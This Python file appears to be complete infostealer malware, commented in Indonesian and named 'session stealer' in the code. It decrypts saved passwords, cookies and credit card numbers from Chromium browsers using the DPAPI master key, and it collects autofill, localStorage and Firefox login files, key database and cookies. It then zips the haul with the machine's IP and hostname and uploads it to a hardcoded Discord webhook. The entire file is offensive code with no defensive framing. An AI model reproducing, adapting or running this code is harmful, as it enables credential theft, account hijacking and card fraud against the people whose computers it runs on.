import os
import sys
import json
import sqlite3
import shutil
import tempfile
import ctypes
import time
import threading
import subprocess
import requests
import zipfile
import io
import socket
import base64
from datetime import datetime
from urllib.parse import urlparse

# ===== TEST MODE FLAG =====
TEST_MODE = False

# ===== Konfigurasi =====
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1531717549358710844/sGgpcpvYX1e-vtr0810aWBmb2ZkMLUq0zA5Lo_3c-seimV9XBYiu6ih7MMeXiXUn9IqJ"
MAX_FILE_SIZE = 9 * 1024 * 1024

# ===== Helper: Output Directory =====
def get_output_dir():
    if TEST_MODE:
        return os.getcwd()
    else:
        return os.path.join(os.environ.get('TEMP', '.'), 'session_stealer_test')

# ===== Fungsi bantu =====
def get_user_data_path():
    return os.environ.get('LOCALAPPDATA', os.path.expanduser('~') + '\\AppData\\Local')

def get_roaming_path():
    return os.environ.get('APPDATA', os.path.expanduser('~') + '\\AppData\\Roaming')

def get_chrome_path():
    return os.path.join(get_user_data_path(), 'Google', 'Chrome', 'User Data')

def get_edge_path():
    return os.path.join(get_user_data_path(), 'Microsoft', 'Edge', 'User Data')

def get_brave_path():
    return os.path.join(get_user_data_path(), 'BraveSoftware', 'Brave-Browser', 'User Data')

def get_opera_path():
    return os.path.join(get_user_data_path(), 'Opera Software', 'Opera Stable')

def get_vivaldi_path():
    return os.path.join(get_user_data_path(), 'Vivaldi', 'User Data')

def get_firefox_profiles():
    profiles_dir = os.path.join(get_roaming_path(), 'Mozilla', 'Firefox', 'Profiles')
    if os.path.exists(profiles_dir):
        return [os.path.join(profiles_dir, d) for d in os.listdir(profiles_dir) if os.path.isdir(os.path.join(profiles_dir, d))]
    return []

# ===== Generate Filename =====
def generate_zip_filename():
    try:
        hostname = socket.gethostname()
        ip_address = socket.gethostbyname(hostname)
    except:
        ip_address = "UNKNOWN"
    timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
    comp_name = os.environ.get('COMPUTERNAME', 'UNKNOWN')
    raw = f"SESSIONSTEALER_{ip_address}_{timestamp}_{comp_name}.zip"
    illegal_chars = '<>:"/\\|?*'
    for char in illegal_chars:
        raw = raw.replace(char, '_')
    return raw

# ===== Chromium Functions =====
def get_chromium_master_key(local_state_path):
    try:
        with open(local_state_path, 'r', encoding='utf-8') as f:
            local_state = json.load(f)
        encrypted_key = local_state['os_crypt']['encrypted_key']
        encrypted_key = base64.b64decode(encrypted_key)
        encrypted_key = encrypted_key[5:]  # Hapus prefix 'DPAPI'
        import win32crypt
        master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
        print(f"[VERBOSE] Master key berhasil diambil (panjang: {len(master_key)} bytes)")
        return master_key
    except Exception as e:
        print(f"[VERBOSE] Master key GAGAL diambil: {e}")
        return None

def decrypt_chromium_value(encrypted_value, master_key):
    """
    Mencoba mendekripsi dengan:
    1. AES-GCM (v10/v11/v20)
    2. DPAPI fallback (langsung pada encrypted_value)
    3. Jika semua gagal, return None
    """
    try:
        if len(encrypted_value) < 3:
            return None
        # Cek prefix
        if encrypted_value.startswith(b'v10') or encrypted_value.startswith(b'v11') or encrypted_value.startswith(b'v20'):
            # AES-GCM
            nonce = encrypted_value[3:15]
            ciphertext = encrypted_value[15:-16]
            tag = encrypted_value[-16:]
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM
            aesgcm = AESGCM(master_key)
            plaintext = aesgcm.decrypt(nonce, ciphertext + tag, None)
            return plaintext.decode('utf-8', errors='ignore')
        else:
            # Fallback: DPAPI langsung pada encrypted_value
            import win32crypt
            decrypted = win32crypt.CryptUnprotectData(encrypted_value, None, None, None, 0)[1]
            return decrypted.decode('utf-8', errors='ignore')
    except Exception as e:
        print(f"[VERBOSE] Decrypt error: {e}")
        return None

def safe_copy_file(src, dst):
    try:
        shutil.copy2(src, dst)
        return True
    except:
        return False

def get_chromium_cookies(profile_path, master_key):
    cookies_path = os.path.join(profile_path, 'Network', 'Cookies')
    if not os.path.exists(cookies_path):
        cookies_path = os.path.join(profile_path, 'Cookies')
        if not os.path.exists(cookies_path):
            return [], []
    temp_dir = tempfile.mkdtemp()
    temp_cookies = os.path.join(temp_dir, 'Cookies')
    if not safe_copy_file(cookies_path, temp_cookies):
        shutil.rmtree(temp_dir, ignore_errors=True)
        return [], []
    conn = sqlite3.connect(temp_cookies)
    conn.text_factory = bytes
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT host_key, name, path, encrypted_value, expires_utc FROM cookies')
    except:
        conn.close()
        shutil.rmtree(temp_dir, ignore_errors=True)
        return [], []
    decrypted_list = []
    raw_list = []
    for row in cursor.fetchall():
        host_key, name, path, encrypted_value, expires_utc = row
        host_key = host_key.decode('utf-8') if isinstance(host_key, bytes) else host_key
        name = name.decode('utf-8') if isinstance(name, bytes) else name
        path = path.decode('utf-8') if isinstance(path, bytes) else path
        if encrypted_value:
            plain = decrypt_chromium_value(encrypted_value, master_key)
            if plain:
                decrypted_list.append({
                    'host': host_key,
                    'name': name,
                    'value': plain,
                    'path': path,
                    'expires': expires_utc
                })
                print(f"[VERBOSE] Cookie decrypted: {name} for {host_key}")
            else:
                raw_list.append({
                    'host': host_key,
                    'name': name,
                    'encrypted_value': base64.b64encode(encrypted_value).decode('ascii'),
                    'path': path,
                    'expires': expires_utc
                })
                print(f"[VERBOSE] Cookie RAW (decrypt failed): {name} for {host_key}")
    conn.close()
    shutil.rmtree(temp_dir, ignore_errors=True)
    return decrypted_list, raw_list

def get_chromium_passwords(profile_path, master_key):
    login_path = os.path.join(profile_path, 'Login Data')
    if not os.path.exists(login_path):
        return [], []
    temp_dir = tempfile.mkdtemp()
    temp_login = os.path.join(temp_dir, 'Login Data')
    if not safe_copy_file(login_path, temp_login):
        shutil.rmtree(temp_dir, ignore_errors=True)
        return [], []
    conn = sqlite3.connect(temp_login)
    conn.text_factory = bytes
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
    except:
        conn.close()
        shutil.rmtree(temp_dir, ignore_errors=True)
        return [], []
    rows = cursor.fetchall()
    decrypted_list = []
    raw_list = []
    for row in rows:
        origin_url, username_value, password_value = row
        origin_url = origin_url.decode('utf-8') if isinstance(origin_url, bytes) else origin_url
        username = username_value.decode('utf-8') if isinstance(username_value, bytes) else ''
        if password_value:
            plain = decrypt_chromium_value(password_value, master_key)
            if plain:
                decrypted_list.append({
                    'url': origin_url,
                    'username': username,
                    'password': plain
                })
                print(f"[VERBOSE] Password decrypted for {origin_url}")
            else:
                raw_list.append({
                    'url': origin_url,
                    'username': username,
                    'encrypted_password': base64.b64encode(password_value).decode('ascii')
                })
                print(f"[VERBOSE] Password RAW (decrypt failed) for {origin_url}")
    conn.close()
    shutil.rmtree(temp_dir, ignore_errors=True)
    return decrypted_list, raw_list

def get_chromium_credit_cards(profile_path, master_key):
    web_data_path = os.path.join(profile_path, 'Web Data')
    if not os.path.exists(web_data_path):
        return [], []
    temp_dir = tempfile.mkdtemp()
    temp_web = os.path.join(temp_dir, 'Web Data')
    if not safe_copy_file(web_data_path, temp_web):
        shutil.rmtree(temp_dir, ignore_errors=True)
        return [], []
    conn = sqlite3.connect(temp_web)
    conn.text_factory = bytes
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards')
    except:
        conn.close()
        shutil.rmtree(temp_dir, ignore_errors=True)
        return [], []
    decrypted_list = []
    raw_list = []
    for row in cursor.fetchall():
        name_on_card, exp_month, exp_year, card_enc = row
        name_on_card = name_on_card.decode('utf-8') if isinstance(name_on_card, bytes) else name_on_card
        if card_enc:
            plain = decrypt_chromium_value(card_enc, master_key)
            if plain:
                decrypted_list.append({
                    'name_on_card': name_on_card,
                    'expiration_month': exp_month,
                    'expiration_year': exp_year,
                    'card_number': plain
                })
                print(f"[VERBOSE] Credit card decrypted for {name_on_card}")
            else:
                raw_list.append({
                    'name_on_card': name_on_card,
                    'expiration_month': exp_month,
                    'expiration_year': exp_year,
                    'encrypted_card': base64.b64encode(card_enc).decode('ascii')
                })
                print(f"[VERBOSE] Credit card RAW (decrypt failed) for {name_on_card}")
    conn.close()
    shutil.rmtree(temp_dir, ignore_errors=True)
    return decrypted_list, raw_list

def get_chromium_autofill(profile_path):
    web_data_path = os.path.join(profile_path, 'Web Data')
    if not os.path.exists(web_data_path):
        return []
    temp_dir = tempfile.mkdtemp()
    temp_web = os.path.join(temp_dir, 'Web Data')
    if not safe_copy_file(web_data_path, temp_web):
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    conn = sqlite3.connect(temp_web)
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT name, value FROM autofill')
    except:
        conn.close()
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    autofills = []
    for row in cursor.fetchall():
        name, value = row
        autofills.append({'name': name, 'value': value})
    conn.close()
    shutil.rmtree(temp_dir, ignore_errors=True)
    return autofills

def get_chromium_local_storage_all(profile_path):
    result = {}
    try:
        import plyvel
        ls_path = os.path.join(profile_path, 'Local Storage', 'leveldb')
        if not os.path.exists(ls_path):
            return result
        db = plyvel.DB(ls_path, create_if_missing=False)
        for key, value in db:
            try:
                parts = key.decode('utf-8', errors='ignore').split('\x00')
                if len(parts) == 2:
                    domain, k = parts
                    v = value.decode('utf-8', errors='ignore')
                    if domain not in result:
                        result[domain] = {}
                    result[domain][k] = v
            except:
                continue
        db.close()
        print(f"[VERBOSE] LocalStorage Chromium: {len(result)} domains ditemukan")
    except ImportError:
        print("[VERBOSE] plyvel tidak tersedia, skip localStorage Chromium")
    except Exception as e:
        print(f"[VERBOSE] Gagal baca localStorage Chromium: {e}")
    return result

def steal_from_chromium(browser_name, user_data_path):
    result = {}
    if not os.path.exists(user_data_path):
        print(f"[VERBOSE] {browser_name} path not found: {user_data_path}")
        return result

    local_state = os.path.join(user_data_path, 'Local State')
    if not os.path.exists(local_state):
        print(f"[VERBOSE] {browser_name} Local State not found")
        return result

    master_key = get_chromium_master_key(local_state)
    if not master_key:
        print(f"[VERBOSE] {browser_name} master_key is None. Cannot decrypt passwords/cookies.")
        return result

    profiles = ['Default']
    for item in os.listdir(user_data_path):
        if item.startswith('Profile') and os.path.isdir(os.path.join(user_data_path, item)):
            profiles.append(item)

    for profile in profiles:
        profile_path = os.path.join(user_data_path, profile)
        if not os.path.exists(profile_path):
            continue
        print(f"[VERBOSE] Processing {browser_name} profile: {profile}")

        # Password
        pass_dec, pass_raw = get_chromium_passwords(profile_path, master_key)
        if pass_dec:
            result[f'{browser_name}_{profile}_passwords'] = pass_dec
        if pass_raw:
            result[f'{browser_name}_{profile}_passwords_raw'] = pass_raw

        # Cookies
        cookie_dec, cookie_raw = get_chromium_cookies(profile_path, master_key)
        if cookie_dec:
            result[f'{browser_name}_{profile}_cookies'] = cookie_dec
        if cookie_raw:
            result[f'{browser_name}_{profile}_cookies_raw'] = cookie_raw

        # Credit Cards
        card_dec, card_raw = get_chromium_credit_cards(profile_path, master_key)
        if card_dec:
            result[f'{browser_name}_{profile}_credit_cards'] = card_dec
        if card_raw:
            result[f'{browser_name}_{profile}_credit_cards_raw'] = card_raw

        # Autofill
        autofill = get_chromium_autofill(profile_path)
        if autofill:
            result[f'{browser_name}_{profile}_autofill'] = autofill

        # LocalStorage
        ls = get_chromium_local_storage_all(profile_path)
        if ls:
            result[f'{browser_name}_{profile}_localStorage'] = ls

    return result

# ===== Firefox Functions =====
def get_firefox_cookies_all(profile_path):
    cookies_file = os.path.join(profile_path, 'cookies.sqlite')
    if not os.path.exists(cookies_file):
        return []
    try:
        import browser_cookie3
        cookies = browser_cookie3.firefox(domain_name='', cookie_file=cookies_file)
        cookie_list = []
        for cookie in cookies:
            cookie_list.append({
                'host': cookie.domain,
                'name': cookie.name,
                'value': cookie.value,
                'path': cookie.path,
                'expires': cookie.expires
            })
        return cookie_list
    except Exception as e:
        print(f"[!] Gagal ambil Firefox cookies: {e}")
        return []

def get_firefox_local_storage(profile_path):
    result = {}
    storage_sqlite = os.path.join(profile_path, 'storage.sqlite')
    if os.path.exists(storage_sqlite):
        try:
            conn = sqlite3.connect(storage_sqlite)
            cursor = conn.cursor()
            cursor.execute('SELECT origin, key, value FROM webappsstore2')
            rows = cursor.fetchall()
            for origin, key, value in rows:
                if origin not in result:
                    result[origin] = {}
                result[origin][key] = value
            conn.close()
            print(f"[VERBOSE] localStorage Firefox: {len(rows)} items dari storage.sqlite")
            return result
        except Exception as e:
            print(f"[VERBOSE] Gagal baca storage.sqlite: {e}")
    try:
        import plyvel
        ls_path = os.path.join(profile_path, 'storage', 'default')
        if os.path.exists(ls_path):
            db = plyvel.DB(ls_path, create_if_missing=False)
            for key, value in db:
                try:
                    parts = key.decode('utf-8', errors='ignore').split('\x00')
                    if len(parts) == 2:
                        origin, k = parts
                        v = value.decode('utf-8', errors='ignore')
                        if origin not in result:
                            result[origin] = {}
                        result[origin][k] = v
                except:
                    continue
            db.close()
            print(f"[VERBOSE] localStorage Firefox: {len(result)} domains dari LevelDB")
            return result
    except ImportError:
        print("[VERBOSE] plyvel tidak tersedia, skip localStorage Firefox LevelDB")
    except Exception as e:
        print(f"[VERBOSE] Gagal baca localStorage Firefox LevelDB: {e}")
    return result

def get_firefox_data(profile_path):
    result = {
        'raw_logins': None,
        'raw_key4': None,
        'all_cookies': [],
        'local_storage': {}
    }
    logins_path = os.path.join(profile_path, 'logins.json')
    key4_path = os.path.join(profile_path, 'key4.db')

    if os.path.exists(logins_path):
        with open(logins_path, 'r', encoding='utf-8') as f:
            result['raw_logins'] = json.load(f)
        print(f"[VERBOSE] logins.json ditemukan di {profile_path}")

    if os.path.exists(key4_path):
        with open(key4_path, 'rb') as f:
            result['raw_key4'] = base64.b64encode(f.read()).decode('ascii')
        print(f"[VERBOSE] key4.db ditemukan di {profile_path}")

    result['all_cookies'] = get_firefox_cookies_all(profile_path)
    print(f"[VERBOSE] Firefox cookies: {len(result['all_cookies'])} total cookies")

    result['local_storage'] = get_firefox_local_storage(profile_path)
    print(f"[VERBOSE] Firefox localStorage: {len(result['local_storage'])} domains")

    return result

def convert_to_cookie_editor_format(cookies):
    result = []
    for c in cookies:
        expires = c.get('expires')
        if expires is None:
            expires = 0
        elif isinstance(expires, (int, float)) and expires > 0:
            if expires > 1e12:
                expires = expires / 1000.0
        else:
            expires = 0
        result.append({
            "domain": c.get('host', ''),
            "name": c.get('name', ''),
            "value": c.get('value', ''),
            "path": c.get('path', '/'),
            "expires": expires
        })
    return result

def create_domain_summary(cookies):
    domain_count = {}
    for c in cookies:
        domain = c.get('host', 'unknown')
        domain_count[domain] = domain_count.get(domain, 0) + 1
    sorted_domains = sorted(domain_count.items(), key=lambda x: x[1], reverse=True)
    return {
        "total_cookies": len(cookies),
        "domains": [{"domain": d, "count": c} for d, c in sorted_domains]
    }

# ===== Send / Save Data =====
def send_data(content, file_bytes=None, filename=None):
    global TEST_MODE
    if TEST_MODE:
        out_dir = get_output_dir()
        if not os.path.exists(out_dir):
            os.makedirs(out_dir)
        if file_bytes:
            file_path = os.path.join(out_dir, filename)
            with open(file_path, 'wb') as f:
                f.write(file_bytes)
            print(f"[TEST] Saved: {file_path}")
        else:
            safe_name = filename.replace('.json', '.txt') if filename else 'message.txt'
            file_path = os.path.join(out_dir, safe_name)
            with open(file_path, 'w', encoding='utf-8') as f:
                f.write(content)
            print(f"[TEST] Saved: {file_path}")
    else:
        try:
            if file_bytes:
                files = {'file': (filename, file_bytes, 'application/json')}
                data = {'content': content}
                requests.post(DISCORD_WEBHOOK, data=data, files=files, timeout=30)
            else:
                requests.post(DISCORD_WEBHOOK, json={'content': content}, timeout=30)
        except Exception as e:
            print(f"[!] Gagal kirim ke Discord: {e}")

def send_zip_to_discord(zip_bytes):
    zip_filename = generate_zip_filename()
    if len(zip_bytes) > 10 * 1024 * 1024:
        chunk_size = 8 * 1024 * 1024
        chunks = [zip_bytes[i:i+chunk_size] for i in range(0, len(zip_bytes), chunk_size)]
        for idx, chunk in enumerate(chunks):
            part_name = f"{zip_filename}.part{idx+1}"
            send_data(f"📦 {part_name} ({idx+1}/{len(chunks)})", file_bytes=chunk, filename=part_name)
    else:
        send_data(f"📦 {zip_filename}", file_bytes=zip_bytes, filename=zip_filename)

# ===== Main =====
def main():
    global TEST_MODE
    if "--test" in sys.argv:
        TEST_MODE = True
        print("[*] TEST MODE ACTIVE: Data will be saved locally in current folder.")
    else:
        TEST_MODE = False
        print("[*] NORMAL MODE: Data will be sent to Discord.")

    import platform
    system_info = {
        'computer_name': os.environ.get('COMPUTERNAME', 'Unknown'),
        'username': os.environ.get('USERNAME', 'Unknown'),
        'os_version': platform.platform(),
        'ip_address': 'Unknown'
    }
    try:
        ip = requests.get('https://api.ipify.org', timeout=5).text
        system_info['ip_address'] = ip
    except:
        pass

    all_data = {
        'system_info.json': json.dumps(system_info, indent=2, ensure_ascii=False)
    }

    # === Chromium Browsers ===
    chromium_browsers = [
        ('Chrome', get_chrome_path()),
        ('Edge', get_edge_path()),
        ('Brave', get_brave_path()),
        ('Opera', get_opera_path()),
        ('Vivaldi', get_vivaldi_path())
    ]
    for name, path in chromium_browsers:
        if os.path.exists(path):
            print(f"[*] Mengambil data dari {name}...")
            data = steal_from_chromium(name, path)
            if data:
                for key, value in data.items():
                    # Jika value berupa list atau dict, simpan sebagai JSON
                    if isinstance(value, (list, dict)):
                        filename = f"{key}.json"
                        all_data[filename] = json.dumps(value, indent=2, ensure_ascii=False)
                    else:
                        # fallback jika bytes (tidak terjadi di sini)
                        all_data[key] = value

    # === Firefox ===
    print("[*] Mengambil data dari Firefox...")
    firefox_profiles = get_firefox_profiles()
    if firefox_profiles:
        for profile_path in firefox_profiles:
            profile_name = os.path.basename(profile_path)
            data = get_firefox_data(profile_path)

            # Cookies
            if data.get('all_cookies'):
                ready = convert_to_cookie_editor_format(data['all_cookies'])
                import_filename = f"Firefox_{profile_name}_all_cookies_ready_to_import.json"
                all_data[import_filename] = json.dumps(ready, indent=2, ensure_ascii=False)
                print(f"[VERBOSE] {import_filename} ({len(ready)} cookies)")

                summary = create_domain_summary(data['all_cookies'])
                summary_filename = f"Firefox_{profile_name}_domain_summary.json"
                all_data[summary_filename] = json.dumps(summary, indent=2, ensure_ascii=False)
                print(f"[VERBOSE] {summary_filename} ({len(summary['domains'])} domains)")

            # LocalStorage
            if data.get('local_storage'):
                ls_filename = f"Firefox_{profile_name}_localStorage.json"
                all_data[ls_filename] = json.dumps(data['local_storage'], indent=2, ensure_ascii=False)
                print(f"[VERBOSE] {ls_filename} ({len(data['local_storage'])} domains)")

            # RAW logins + key4
            if data.get('raw_logins'):
                filename = f"Firefox_{profile_name}_logins_raw.json"
                all_data[filename] = json.dumps(data['raw_logins'], indent=2, ensure_ascii=False)
            if data.get('raw_key4'):
                filename = f"Firefox_{profile_name}_key4_base64.txt"
                all_data[filename] = data['raw_key4']
    else:
        print("[!] Tidak ada profile Firefox ditemukan.")

    # === Buat ZIP archive ===
    print("[*] Creating ZIP archive...")
    zip_buffer = io.BytesIO()
    with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zipf:
        for filename, content in all_data.items():
            if isinstance(content, bytes):
                zipf.writestr(filename, content)
            else:
                zipf.writestr(filename, content)
    zip_bytes = zip_buffer.getvalue()

    send_zip_to_discord(zip_bytes)

    if TEST_MODE:
        print(f"[*] Test data saved in: {get_output_dir()}")
    print("[*] Selesai.")

if __name__ == "__main__":
    main()